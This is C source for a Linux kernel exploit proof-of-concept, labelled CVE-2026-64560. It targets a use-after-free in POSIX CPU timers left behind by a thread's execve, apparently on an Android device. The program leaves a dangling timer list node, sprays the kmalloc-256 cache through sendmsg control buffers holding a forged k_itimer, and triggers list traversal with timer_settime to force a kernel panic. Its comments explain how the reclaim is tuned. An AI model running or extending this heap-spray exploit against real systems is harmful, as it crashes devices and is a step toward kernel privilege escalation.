/* cve_2026_64560_reclaim.c —— 证明回收（reclaim）真发生了
 *
 * 现状（源码级已确认，不是猜测）：
 *   1) posix_timers_cache = kmem_cache_create("posix_timers_cache", 240, 0,
 *                                            SLAB_PANIC, NULL);
 *      SLAB_MERGE_DEFAULT=y 且无 SLAB_ACCOUNT ⇒ 与 kmalloc-256 合并。
 *      sock_kmalloc(sk, 240) 走同一个 cache。
 *   2) fs/exec.c de_thread(): release_task(leader)  [leader->sighand = NULL]
 *      之后才 exit_itimers(sig)。
 *   3) itimer_delete() -> timer_delete_hook() -> posix_cpu_timer_del():
 *          p = timer->it.cpu.task;              == 老 group_leader
 *          sighand = lock_task_sighand(p);      p->sighand == NULL
 *          if (sighand == NULL)                  => list_del 被跳过
 *              WARN_ON_ONCE(!list_empty(&timer->it.cpu.entry));
 *      ⇒ it.cpu.entry 仍留在 sig->cpu_timers[CPUCLOCK_SCHED=2] 上，
 *        随后 call_rcu(&tmr->it.rcu, k_itimer_rcu_free) 延迟释放。
 *   4) 触发器（同步、无需 tick）：arm_timer() 在每次 timer_settime 时
 *          list_for_each_entry(next, head, entry)
 *              if (nt->expires < next->expires) break;   读 next+0x10
 *      也就是直接解引用那个悬空节点。只要悬空槽被我们的 240B 对象盖掉，
 *      next->entry.next = 0x4141... 会让下一次遍历在 next->expires 处 fault
 *      ⇒ panic == 回收成功。
 *
 * 因此本轮判据：spray 版本必然 panic；NO_SPRAY 对照必须活着。
 *
 * 上一版为什么静默（本版全部修掉）：
 *   a) 每 socket 的 sock_kmalloc 受 optmem_max=20480 限制，一个 socket 最多
 *      ~85 个 240B 缓冲；128 线程压一个 socketpair 时第 86 个起根本没分配。
 *      ⇒ 现在一线程一 socketpair。
 *   b) 老版把 sendmsg 阻塞在 AF_UNIX dgram 队列上，而 max_dgram_qlen=600，
 *      要 601 个 skb 才算"满"，几乎填不满 ⇒ 根本没阻塞。
 *      ⇒ 改用 SOCK_STREAM + 小 SO_SNDBUF，几 KB 就能把队列塞满。
 *   c) 释放走 call_rcu，真正 kfree 发生在我们喷完之后，且只落在 call_rcu
 *      那个 CPU 的 per-CPU freelist 上。
 *      ⇒ 绑核 + 持续 churn（每次 240B 对象活 DWELL_MS 毫秒），而不是一次性。
 *   d) 只在 exec 后喷一次就结束，没有反复触发遍历。
 *      ⇒ 主线程高频 timer_settime(B)，每次 arm_timer 都遍历一次链表。
 *
 * 用法：
 *   THREADS=64 DWELL_MS=10 ROUNDS=400 ./cve_2026_64560_reclaim     # 预期 panic
 *   NO_SPRAY=1 ROUNDS=400            ./cve_2026_64560_reclaim      # 对照，应存活
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <sys/wait.h>

static char g_self[256];
static int env_on(const char *k, int d) { const char *v = getenv(k); return v ? atoi(v) : d; }
static void put64(unsigned char *b, int off, unsigned long v) { memcpy(b + off, &v, 8); }

static void pin_cpu(void)
{
    int cpu = env_on("CPU", -1);
    if (cpu < 0) cpu = sched_getcpu();
    if (cpu < 0) cpu = 0;
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    int r = sched_setaffinity(0, sizeof(s), &s);
    char buf[16];
    snprintf(buf, sizeof(buf), "%d", cpu);
    setenv("CPU", buf, 1);                 /* 跨 exec 传给 helper */
    fprintf(stderr, "[rcl] pin cpu=%d (rc=%d, now=%d)\n", cpu, r, sched_getcpu());
}

/* ── 伪造内容：一个"已到期、SIGEV_NONE、一次性"的 cpu_timer_list ───────── */
static unsigned char g_ctl[240];

static void build_ctl(void)
{
    memset(g_ctl, 0, sizeof(g_ctl));
    size_t clen = sizeof(g_ctl);
    memcpy(g_ctl + 0x00, &clen, 8);            /* cmsg_len = 240 */
    int lvl = 0x1111, typ = 0x2222;            /* level != SOL_SOCKET ⇒ scm_send 跳过 */
    memcpy(g_ctl + 0x08, &lvl, 4);
    memcpy(g_ctl + 0x0c, &typ, 4);

    /* k_itimer 字段（808SH 实测偏移） */
    put64(g_ctl, 0x20, 0);                     /* it_lock        = 0（未加锁） */
    put64(g_ctl, 0x50, 1);                     /* it_sigev_notify= SIGEV_NONE */
    put64(g_ctl, 0x58, 0);                     /* it_signal      = NULL */
    put64(g_ctl, 0x60, 0);                     /* it_pid/process = NULL */
    put64(g_ctl, 0x68, 0);                     /* sigq           = NULL */
    put64(g_ctl, 0x78, 0x4141414141414141UL);  /* it.cpu.entry.next ← 遍历时炸点 */
    put64(g_ctl, 0x80, 0x4141414141414142UL);  /* it.cpu.entry.prev */
    put64(g_ctl, 0x88, 0);                     /* it.cpu.expires = 0（视为已到期） */
    put64(g_ctl, 0x90, 0);                     /* it.cpu.incr    = 0 */
    put64(g_ctl, 0x98, 0);                     /* it.cpu.task    = NULL */
    put64(g_ctl, 0xa0, 0);                     /* it.cpu.firing  = 0 */
}

static volatile unsigned long g_allocs, g_arms, g_early;

/* ── spray 线程：每轮持有一个 240B (kmalloc-256) 内核缓冲 DWELL_MS 毫秒 ── */
static void *sprayer(void *arg)
{
    long idx = (long)arg;
    int dwell = env_on("DWELL_MS", 10);
    int sv[2];
    if (idx > 0 && env_on("SPREAD", 0)) {          /* 分散到所有核 */
        int ncpu = sysconf(_SC_NPROCESSORS_ONLN);
        cpu_set_t s; CPU_ZERO(&s); CPU_SET((int)(idx % (ncpu > 0 ? ncpu : 1)), &s);
        sched_setaffinity(0, sizeof(s), &s);
    }
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
        __sync_fetch_and_add(&g_early, 1);
        return NULL;
    }
    int snd = 4096;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
    setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));

    /* 把对端接收队列塞满：SOCK_STREAM 按字节记账，几 KB 就满 */
    int fl = fcntl(sv[0], F_GETFL, 0);
    fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
    static char fill[16384];
    memset(fill, 0x42, sizeof(fill));
    long tot = 0;
    for (;;) {
        ssize_t n = send(sv[0], fill, sizeof(fill), MSG_NOSIGNAL);
        if (n <= 0) break;
        tot += n;
        if (tot > (1 << 20)) break;
    }
    fcntl(sv[0], F_SETFL, fl);

    struct timeval tv;
    tv.tv_sec = dwell / 1000;
    tv.tv_usec = (dwell % 1000) * 1000;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

    char tiny[8] = {0};
    struct iovec iov = { .iov_base = tiny, .iov_len = sizeof(tiny) };
    for (;;) {
        struct msghdr mh;
        memset(&mh, 0, sizeof(mh));
        mh.msg_iov = &iov;
        mh.msg_iovlen = 1;
        mh.msg_control = g_ctl;
        mh.msg_controllen = sizeof(g_ctl);
        /* 进 ___sys_sendmsg ⇒ sock_kmalloc(240) + copy_from_user
         * ⇒ 在 unix_stream_sendmsg 里 sleep DWELL_MS ⇒ sock_kfree_s
         * 这就是"分配-驻留-释放"的循环 */
        sendmsg(sv[0], &mh, 0);
        __sync_fetch_and_add(&g_allocs, 1);
    }
    return NULL;
}

static int helper_main(void)
{
    setvbuf(stderr, NULL, _IONBF, 0);
    int threads = env_on("THREADS", 64);
    int rounds = env_on("ROUNDS", 400);
    int gap_us = env_on("ARM_GAP_US", 700);
    int warmup = env_on("WARMUP_MS", 250);
    int no_spray = env_on("NO_SPRAY", 0);

    pin_cpu();
    build_ctl();

    /* B：进程级 CPU 定时器。每次 timer_settime 都会 arm_timer() 遍历
     * sig->cpu_timers[2]，把悬空节点读一遍。 */
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t B = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &B) != 0) {
        fprintf(stderr, "[rcl] timer_create failed errno=%d\n", errno);
        return 2;
    }

    fprintf(stderr, "[rcl] helper: threads=%d dwell=%d rounds=%d spray=%d\n",
            threads, env_on("DWELL_MS", 10), rounds, !no_spray);

    if (!no_spray) {
        for (long i = 0; i < threads; i++) {
            pthread_t th;
            if (pthread_create(&th, NULL, sprayer, (void *)i) != 0) {
                fprintf(stderr, "[rcl] pthread_create stop at %ld\n", i);
                break;
            }
            /* 默认不 detach 会泄漏 join 句柄，但进程本来就不退出 */
            pthread_detach(th);
        }
    }
    usleep(warmup * 1000);      /* 让 exec 路径那次 call_rcu 真正跑完 */

    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000000;   /* 1ms CPU，反复 arm */

    for (int i = 0; i < rounds; i++) {
        timer_settime(B, 0, &its, NULL);   /* ← arm_timer 遍历 sig->cpu_timers[2] */
        __sync_fetch_and_add(&g_arms, 1);
        if (gap_us > 0) usleep(gap_us);
        if ((i & 63) == 0)
            fprintf(stderr, "[rcl] arm=%d allocs=%lu early=%lu\n",
                    i, g_allocs, g_early);
    }
    fprintf(stderr, "[rcl] SUSTAINED: arms=%lu allocs=%lu early=%lu (no crash)\n",
            g_arms, g_allocs, g_early);
    return 0;
}

static void *exec_thread(void *arg)
{
    (void)arg;
    char *argv[] = { g_self, (char *)"--helper", NULL };
    execve(g_self, argv, environ);
    _exit(111);
}

static int child_attempt(void)
{
    pin_cpu();

    /* A：进程级 CPU 定时器，由 group_leader（本线程）持有。
     * 另一个线程 execve ⇒ de_thread 先 release_task(leader) 再 exit_itimers
     * ⇒ A 的 it.cpu.entry 留在 sig->cpu_timers[2] 上，A 被 call_rcu 释放。 */
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t A = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &A) != 0) {
        fprintf(stderr, "[rcl] timer_create(A) errno=%d\n", errno);
        return 2;
    }
    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000000;
    timer_settime(A, 0, &its, NULL);

    fprintf(stderr, "[rcl] child: A armed, exec in second thread\n");

    pthread_t th;
    if (pthread_create(&th, NULL, exec_thread, NULL) != 0) return 3;
    for (;;) pause();               /* 等 de_thread 把我 release 掉 */
}

int main(int argc, char **argv)
{
    if (argc > 1 && strcmp(argv[1], "--helper") == 0) return helper_main();

    ssize_t n = readlink("/proc/self/exe", g_self, sizeof(g_self) - 1);
    if (n <= 0) snprintf(g_self, sizeof(g_self), "%s",
                         "/data/local/tmp/cve_2026_64560_reclaim");
    else g_self[n] = 0;

    setvbuf(stderr, NULL, _IONBF, 0);
    fprintf(stderr, "[rcl] start (self=%s)\n", g_self);
    return child_attempt();
}
